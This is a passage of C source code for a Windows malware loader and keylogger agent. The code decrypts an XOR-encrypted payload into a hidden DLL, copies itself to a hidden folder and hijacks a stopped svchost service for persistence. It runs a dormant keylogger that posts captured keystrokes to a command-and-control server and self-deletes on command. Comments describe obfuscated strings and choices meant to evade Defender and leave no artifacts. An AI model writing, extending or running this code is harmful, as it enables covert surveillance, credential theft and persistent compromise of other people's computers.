    }

    BYTE *data = (BYTE *)malloc((size_t)size);
    if (data == NULL) {
        CloseHandle(file);
        return false;
    }

    DWORD read = 0U;
    const BOOL ok = ReadFile(file, data, size, &read, NULL);
    CloseHandle(file);

    if (!ok || read != size) {
        free(data);
        return false;
    }

    for (DWORD i = 0U; i < size; i++) {
        data[i] ^= (BYTE)FS_PAYLOAD_XOR_KEY;
    }

    *data_out = data;
    *size_out = size;
    return true;
}

static const unsigned char FS_E_DOT_TMP[4] = {0x74, 0x2E, 0x37, 0x2A};

static bool fs_loader_write_dll(const fs_loader_paths_s *paths, const BYTE *data, DWORD size) {
    if (paths == NULL || data == NULL || size == 0U) {
        return false;
    }

    /* Write to .tmp first, then rename to avoid exposing a partial DLL. */
    if (CreateDirectoryA(paths->folder, NULL) == 0 && GetLastError() != ERROR_ALREADY_EXISTS) {
        return false;
    }

    char temp_dll[FS_LOADER_PATH_MAX] = {0};
    char dot_tmp[8] = {0};
    (void)fs_decode_str(dot_tmp, sizeof(dot_tmp), FS_E_DOT_TMP, sizeof(FS_E_DOT_TMP));
    if (!fs_copy_string(temp_dll, sizeof(temp_dll), paths->hidden_dll) ||
        !fs_replace_extension(temp_dll, sizeof(temp_dll), dot_tmp)) {
        return false;
    }

    HANDLE file = CreateFileA(temp_dll, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                              FILE_ATTRIBUTE_HIDDEN, NULL);
    if (file == INVALID_HANDLE_VALUE) {
        return false;
    }

    DWORD written = 0U;
    const BOOL ok = WriteFile(file, data, size, &written, NULL);
    CloseHandle(file);

    if (!ok || written != size) {
        (void)DeleteFileA(temp_dll);
        return false;
    }

    if (MoveFileExA(temp_dll, paths->hidden_dll, MOVEFILE_REPLACE_EXISTING) == 0) {
        (void)DeleteFileA(temp_dll);
        return false;
    }

    return true;
}

static bool fs_loader_copy_self(const fs_loader_paths_s *paths) {
    if (paths == NULL) {
        return false;
    }

    if (CreateDirectoryA(paths->folder, NULL) == 0 && GetLastError() != ERROR_ALREADY_EXISTS) {
        return false;
    }

    (void)DeleteFileA(paths->hidden_exe);
    return CopyFileA(paths->current_exe, paths->hidden_exe, FALSE) != 0;
}

static bool fs_loader_copy_enc(const fs_loader_paths_s *paths) {
    if (paths == NULL) {
        return false;
    }

    char dest[FS_LOADER_PATH_MAX] = {0};
    char dot_enc[8] = {0};
    if (!fs_copy_string(dest, sizeof(dest), paths->hidden_exe) ||
        !fs_decode_str(dot_enc, sizeof(dot_enc), FS_E_DOT_ENC, sizeof(FS_E_DOT_ENC)) ||
        !fs_replace_extension(dest, sizeof(dest), dot_enc)) {
        return false;
    }
    (void)DeleteFileA(dest);
    return CopyFileA(paths->enc_payload, dest, FALSE) != 0;
}

static bool fs_write_status_file(const char *dll_path, int status, const char *info);

/* Append one line to a local debug log so loader failures are diagnosable. */
static void fs_debug_log(const char *msg) {
    FILE *file = fopen("fs_loader_debug.log", "a");
    if (file == NULL) {
        return;
    }
    (void)fprintf(file, "%s\n", msg);
    fclose(file);
}

/*
 * Schedule the running helper image for deletion at next reboot. A running
 * executable cannot be removed immediately, so defer to reboot (self-cleanup).
 */
static void fs_helper_self_delete(void) {
    char self[MAX_PATH] = {0};
    const DWORD written = GetModuleFileNameA(NULL, self, (DWORD)sizeof(self));
    if (written == 0U || (size_t)written >= sizeof(self)) {
        return;
    }
    (void)MoveFileExA(self, NULL, MOVEFILE_DELAY_UNTIL_REBOOT);
}

/* Post one captured batch to the C2 under the shared agent id. */
static bool fs_keylog_helper_send(fs_agent_ctx_s *ctx, const char *text) {
    char result[FS_OUTPUT_MAX + FS_RESULT_EXTRA] = {0};
    const int result_len = snprintf(result, sizeof(result), "%s %s", ctx->agent_id, text);
    if (result_len < 0 || (size_t)result_len >= sizeof(result)) {
        return false;
    }
    char resp[FS_STATUS_LINE_MAX] = {0};
    return fs_http_post(ctx, L"/result", result, (size_t)result_len,
                        resp, sizeof(resp), NULL);
}

/*
 * Post a "[kl]" status line to the C2 so the operator can trace the helper
 * live over HTTP, without a local log file that would leave an artifact.
 */
static void fs_keylog_helper_log(fs_agent_ctx_s *ctx, const char *msg) {
    char line[FS_STATUS_LINE_MAX] = {0};
    const int written = snprintf(line, sizeof(line), "[kl] %s", msg);
    if (written < 0 || (size_t)written >= sizeof(line)) {
        return;
    }
    (void)fs_keylog_helper_send(ctx, line);
}

/*
 * User-session keylog helper: wait for a start signal, capture, and send each
 * batch directly to the C2 (on Enter, on a periodic safety timer, and on the
 * stop signal). A die signal makes it self-delete and exit. result.dat is only
 * a local backup when a send fails.
 */
static int fs_keylog_helper_run(const char *folder) {
    if (folder == NULL || folder[0] == '\0') {
        return 1;
    }

    /*
     * Singleton: re-running the loader spawns another helper, so a second
     * instance must not start. The named mutex is held for the whole process
     * lifetime (the OS releases it on exit).
     */
    char mutex_name[16] = {0};
    if (!fs_decode_str(mutex_name, sizeof(mutex_name), FS_E_MUTEX, sizeof(FS_E_MUTEX))) {
        return 1;
    }
    HANDLE singleton = CreateMutexA(NULL, TRUE, mutex_name);
    if (singleton == NULL || GetLastError() == ERROR_ALREADY_EXISTS) {
        if (singleton != NULL) {
            CloseHandle(singleton);
        }
        return 0;
    }

    fs_agent_ctx_s ctx = {0};
    if (!fs_http_client_init(&ctx, folder)) {
        fs_debug_log("keylog helper: client init FAILED");
        return 1;
    }

    for (;;) {
        if (handoff_signal_exists(folder, HANDOFF_SIG_DIE)) {
            break;
        }
        if (!handoff_signal_exists(folder, HANDOFF_SIG_START)) {
            Sleep((DWORD)FS_KEYLOG_POLL_MS);
            continue;
        }

        handoff_signal_clear(folder, HANDOFF_SIG_START);
        handoff_signal_clear(folder, HANDOFF_SIG_STOP);
        handoff_result_clear(folder);

        const char *start_msg = keylog_start();
        if (!keylog_is_active()) {
            if (start_msg != NULL) {
                (void)fs_keylog_helper_send(&ctx, start_msg);
            }
            continue;
        }

        const DWORD begin = GetTickCount();
        DWORD last_flush = begin;
        while (!handoff_signal_exists(folder, HANDOFF_SIG_STOP) &&
               !handoff_signal_exists(folder, HANDOFF_SIG_DIE)) {
            if (GetTickCount() - begin > (DWORD)FS_KEYLOG_CAP_MS) {
                break;
            }
            const bool flush_now =
                keylog_flush_pending() ||
                (GetTickCount() - last_flush >= (DWORD)FS_KEYLOG_FLUSH_MS);
            if (flush_now) {
                char chunk[FS_OUTPUT_MAX] = {0};
                const size_t drained = keylog_drain(chunk, sizeof(chunk));
                if (drained > 0U) {
                    if (!fs_keylog_helper_send(&ctx, chunk)) {
                        (void)handoff_result_write(folder, chunk);
                        fs_keylog_helper_log(&ctx, "send FAILED -> backup");
                    }
                    last_flush = GetTickCount();
                }
            }
            Sleep((DWORD)FS_KEYLOG_POLL_MS);
        }

        char captured[FS_OUTPUT_MAX] = {0};
        const size_t captured_len = keylog_drain(captured, sizeof(captured));
        if (captured_len > 0U && !fs_keylog_helper_send(&ctx, captured)) {
            (void)handoff_result_write(folder, captured);
        }
        (void)keylog_stop(captured, sizeof(captured));
        handoff_signal_clear(folder, HANDOFF_SIG_STOP);
    }

    fs_helper_self_delete();
    return 0;
}

static int fs_loader_run(const fs_loader_paths_s *paths) {
    if (paths == NULL) {
        return 1;
    }
    fs_debug_log("run: start");

    BYTE *payload = NULL;
    DWORD payload_size = 0U;
    if (!fs_loader_read_payload(paths->enc_payload, &payload, &payload_size)) {
        char message[FS_MESSAGE_MAX] = {0};
        (void)snprintf(message, sizeof(message), "Cannot read payload:\n%s", paths->enc_payload);
        fs_debug_log("run: payload read FAILED");
        fs_show_error(message);
        return 1;
    }
    fs_debug_log("run: payload ok");

    /*
     * Stage the persistence helper executable and its encrypted payload. The
     * staged executable is later spawned as the dormant user-session keylog
     * helper. Best-effort: a failure here only affects staging.
     */
    {
        char msg[FS_STATUS_LINE_MAX] = {0};
        (void)snprintf(msg, sizeof(msg), "run: folder=%s", paths->folder);
        fs_debug_log(msg);
    }

    const bool copied_self = fs_loader_copy_self(paths);
    const bool copied_enc = fs_loader_copy_enc(paths);
    {
        char msg[FS_STATUS_LINE_MAX] = {0};
        (void)snprintf(msg, sizeof(msg), "run: copy self=%d enc=%d", copied_self, copied_enc);
        fs_debug_log(msg);
    }

    /*
     * Persist directly when elevated: write the DLL then hijack a stopped
     * svchost service (replaces the blocking runas/UAC path, #9). The outcome
     * is written to svc_status.txt so a failed hijack is diagnosable in the VM.
     */
    char info[FS_STATUS_LINE_MAX] = {0};
    int status = -1;
    if (fivenine_has_elevated_rights()) {
        fs_debug_log("run: elevated");
        if (fs_loader_write_dll(paths, payload, payload_size)) {
            status = (int)fivenine_svc_install(paths->hidden_dll, info, sizeof(info));
        } else {
            (void)snprintf(info, sizeof(info), "cannot write DLL to WebCache");
        }
        {
            char msg[FS_STATUS_LINE_MAX] = {0};
            (void)snprintf(msg, sizeof(msg), "run: persist status=%d info=%.200s", status, info);
            fs_debug_log(msg);
        }
    } else {
        (void)snprintf(info, sizeof(info), "not elevated: run as admin to persist");
        fs_debug_log("run: NOT elevated");
    }
    const bool status_written = fs_write_status_file(paths->hidden_dll, status, info);
    {
        char msg[FS_STATUS_LINE_MAX] = {0};
        (void)snprintf(msg, sizeof(msg), "run: status_file=%d", status_written);
        fs_debug_log(msg);
    }

    /*
     * Spawn the user-session keylog helper from this (session 1) process. A
     * normal CreateProcess stays in the same session, so no cross-session
     * injection or token manipulation is needed (both are flagged by Defender).
     * The helper stays dormant until the operator sends KEYLOG.
     */
    if (copied_self) {
        char keylog_mode[16] = {0};
        char cmdline[FS_LOADER_PATH_MAX + MAX_PATH + 64] = {0};
        const int cmd_written =
            fs_decode_str(keylog_mode, sizeof(keylog_mode), FS_E_KEYLOG_MODE,
                          sizeof(FS_E_KEYLOG_MODE))
                ? snprintf(cmdline, sizeof(cmdline), "\"%s\" %s \"%s\"", paths->hidden_exe,
                           keylog_mode, paths->folder)
                : -1;
        if (cmd_written > 0 && (size_t)cmd_written < sizeof(cmdline)) {
            STARTUPINFOA si = {0};
            si.cb = sizeof(si);
            PROCESS_INFORMATION pi = {0};
            if (CreateProcessA(NULL, cmdline, NULL, NULL, FALSE, 0U, NULL, NULL, &si, &pi)) {
                CloseHandle(pi.hThread);
                CloseHandle(pi.hProcess);
                fs_debug_log("run: keylog helper spawned");
            } else {
                fs_debug_log("run: keylog helper spawn FAILED");
            }
        } else {
            fs_debug_log("run: keylog helper cmdline build FAILED");
        }
    }

    free(payload);
    payload = NULL;
    return 0;
}

static bool fs_write_status_file(const char *dll_path, int status, const char *info) {
    if (dll_path == NULL || info == NULL) {
        return false;
    }

    char folder[MAX_PATH] = {0};
    char path[FS_STATUS_PATH_MAX] = {0};
    char status_name[32] = {0};
    if (!fs_decode_str(status_name, sizeof(status_name), FS_E_SVC_STATUS,
                       sizeof(FS_E_SVC_STATUS))) {
        return false;
    }
    if (!fs_get_dir(folder, sizeof(folder), dll_path) ||
        !fs_join_path(path, sizeof(path), folder, status_name)) {
        return false;
    }

    FILE *file = fopen(path, "w");
    if (file == NULL) {
        return false;
    }

    const int written = fprintf(file, "%d %s\n", status, info);
    fclose(file);
    return written >= 0;
}

static int fs_service_helper_run(const char *mode, const fs_loader_paths_s *paths,
                                 const char *dll_path) {
    if (mode == NULL || paths == NULL) {
        return 1;
    }

    const char *target_dll =
        (dll_path != NULL && dll_path[0] != '\0') ? dll_path : paths->hidden_dll;
    char info[FS_STATUS_LINE_MAX] = {0};
    fivenine_status_e status = FIVENINE_ERR_PARAM;
    char mode_persist[32] = {0};
    char mode_unpersist[32] = {0};

    (void)fs_decode_str(mode_persist, sizeof(mode_persist), FS_E_SVC_PERSIST,
                        sizeof(FS_E_SVC_PERSIST));
    (void)fs_decode_str(mode_unpersist, sizeof(mode_unpersist), FS_E_SVC_UNPERSIST,
                        sizeof(FS_E_SVC_UNPERSIST));

    if (strcmp(mode, mode_persist) == 0) {
        /*
         * The payload DLL is delivered encrypted and staged on disk only here,
         * just before the service hijack points at it.
         */
        BYTE *payload = NULL;
        DWORD payload_size = 0U;
        if (fs_loader_read_payload(paths->enc_payload, &payload, &payload_size) &&
            fs_loader_write_dll(paths, payload, payload_size)) {
            status = fivenine_svc_install(target_dll, info, sizeof(info));
        } else {
            (void)snprintf(info, sizeof(info), "cannot stage DLL from payload");
            status = FIVENINE_ERR_PARAM;
        }
        free(payload);
    } else if (strcmp(mode, mode_unpersist) == 0) {
        status = fivenine_svc_uninstall(info, sizeof(info));
    }

    (void)fs_write_status_file(target_dll, (int)status, info);
    return status == FIVENINE_OK ? 0 : 1;
}
#endif /* !BUILD_DLL */

#ifdef BUILD_DLL
/*
 * Exported so the reflective loader can resolve and call it directly: the CRT
 * entry point (DllMainCRTStartup) skips the user DllMain for a reflectively
 * mapped image whose __proc_attached BSS global is still zero.
 */
__declspec(dllexport) BOOL WINAPI DllMain(HINSTANCE instance, DWORD reason, LPVOID reserved) {
    (void)reserved;

    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(instance);
        HANDLE thread = CreateThread(NULL, 0, fs_agent_run, NULL, 0, NULL);
        if (thread != NULL) {
            CloseHandle(thread);
        }
    }

    return TRUE;
}

static void fs_service_report(fs_service_state_s *state, DWORD current_state,
                              DWORD accepted_controls) {
    if (state == NULL || state->status_handle == NULL) {
        return;
    }

    SERVICE_STATUS status = {0};
    status.dwServiceType = SERVICE_WIN32_SHARE_PROCESS;
    status.dwCurrentState = current_state;
    status.dwControlsAccepted = accepted_controls;
    (void)SetServiceStatus(state->status_handle, &status);
}

static DWORD WINAPI fs_service_control(DWORD control, DWORD event_type, LPVOID context,
                                       LPVOID event_data) {
    (void)event_type;
    (void)event_data;

    fs_service_state_s *state = (fs_service_state_s *)context;
    if (state == NULL) {
        return ERROR_INVALID_PARAMETER;
    }

    if (control == SERVICE_CONTROL_STOP || control == SERVICE_CONTROL_SHUTDOWN) {
        fs_service_report(state, SERVICE_STOPPED, 0U);
        if (state->stop_event != NULL) {
            (void)SetEvent(state->stop_event);
        }
    }

    return NO_ERROR;
}

__declspec(dllexport) void WINAPI ServiceMain(DWORD argc, LPSTR *argv) {
    /* Fallback service name (XOR-encoded); the SCM passes the real one. */
    static const unsigned char FS_SVC_NAME[11] = {
        0x3C, 0x29, 0x35, 0x39, 0x33, 0x3F, 0x2E, 0x23, 0x09, 0x2C, 0x39
    };
    char fallback_name[16] = {0};
    (void)wr_decode_string(fallback_name, sizeof(fallback_name), FS_SVC_NAME,
                           sizeof(FS_SVC_NAME), FS_MSG_KEY, sizeof(FS_MSG_KEY));
    const char *service_name = (argc > 0U && argv != NULL && argv[0] != NULL && argv[0][0] != '\0')
                                   ? argv[0]
                                   : fallback_name;

    fs_service_state_s state = {0};
    state.stop_event = CreateEventA(NULL, TRUE, FALSE, NULL);
    state.status_handle =
        RegisterServiceCtrlHandlerExA(service_name, fs_service_control, &state);

    fs_service_report(&state, SERVICE_START_PENDING, 0U);
    fs_service_report(&state, SERVICE_RUNNING, SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);

    if (state.stop_event != NULL) {
        (void)WaitForSingleObject(state.stop_event, INFINITE);
    }

    fs_service_report(&state, SERVICE_STOPPED, 0U);
    if (state.stop_event != NULL) {
        CloseHandle(state.stop_event);
        state.stop_event = NULL;
    }
}
#endif /* BUILD_DLL */

#ifndef BUILD_DLL
int main(int argc, char **argv) {
    fs_hide_console();

    char mode_keylog[16] = {0};
    (void)fs_decode_str(mode_keylog, sizeof(mode_keylog), FS_E_KEYLOG_MODE,
                        sizeof(FS_E_KEYLOG_MODE));
    if (argc > 2 && strcmp(argv[1], mode_keylog) == 0) {
        return fs_keylog_helper_run(argv[2]);
    }

    fs_debug_log("main: start");

    fs_loader_paths_s paths = {0};
    if (!fs_loader_paths_build(&paths)) {
        fs_debug_log("main: paths build FAILED");
        return 1;
    }
    fs_debug_log("main: paths ok");

    char mode_persist[32] = {0};
    char mode_unpersist[32] = {0};
    (void)fs_decode_str(mode_persist, sizeof(mode_persist), FS_E_SVC_PERSIST,
                        sizeof(FS_E_SVC_PERSIST));
    (void)fs_decode_str(mode_unpersist, sizeof(mode_unpersist), FS_E_SVC_UNPERSIST,
                        sizeof(FS_E_SVC_UNPERSIST));

    if (argc > 1 &&
        (strcmp(argv[1], mode_persist) == 0 || strcmp(argv[1], mode_unpersist) == 0)) {
        const char *dll_path =
            (argc > 2 && argv[2] != NULL && argv[2][0] != '\0') ? argv[2] : paths.hidden_dll;
        return fs_service_helper_run(argv[1], &paths, dll_path);
    }

    return fs_loader_run(&paths);
}
#endif /* !BUILD_DLL */
